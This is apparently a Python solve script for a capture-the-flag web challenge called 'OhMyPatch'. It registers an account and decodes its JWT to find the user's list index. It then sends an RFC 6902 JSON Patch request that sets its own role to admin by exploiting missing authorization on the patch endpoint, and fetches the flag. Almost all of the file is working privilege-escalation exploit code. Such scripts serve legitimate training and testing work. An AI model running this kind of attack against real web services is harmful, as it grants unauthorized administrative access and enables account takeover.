#!/usr/bin/env python3
"""OhMyPatch solve: register, then PATCH /patch (RFC 6902 JSON Patch) to set
the requesting user's role to admin (missing authz on a list-index pointer),
then read /flag."""
import json, sys, time, random, string
import requests

B = sys.argv[1] if len(sys.argv) > 1 else "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
u = "om" + "".join(random.choices(string.ascii_lowercase, k=6))

# 1. register — required fields leak one at a time; provide all
body = {"username": u, "password": "p", "name": u, "age": 20, "department": "IT"}
r = requests.post(B + "/register", json=body, timeout=10)
tok = r.json()["access_token"]
H = {"Authorization": "Bearer " + tok}
print("registered:", u)

# 2. find our index in /users (id from JWT sub may not equal list index)
me = int(json.loads(__import__("base64").urlsafe_b64decode(tok.split(".")[1] + "=="))["sub"])
users = requests.get(B + "/users", headers=H, timeout=10).json()["users"]
idx = next(i for i, x in enumerate(users) if x["id"] == me)
print("user id", me, "-> list index", idx)

# 3. privilege-escalate: replace our role via JSON Patch (RFC 6902)
patch = [{"op": "replace", "path": f"/users/{idx}/role", "value": "admin"}]
rp = requests.patch(B + "/patch", headers=H, json=patch, timeout=10).json()
print("patched role:",
      next((x["role"] for x in rp["users"] if x["id"] == me), "??"))

# 4. read the flag
fl = requests.get(B + "/flag", headers=H, timeout=10).json()
print("[+] FLAG:", fl.get("flag"))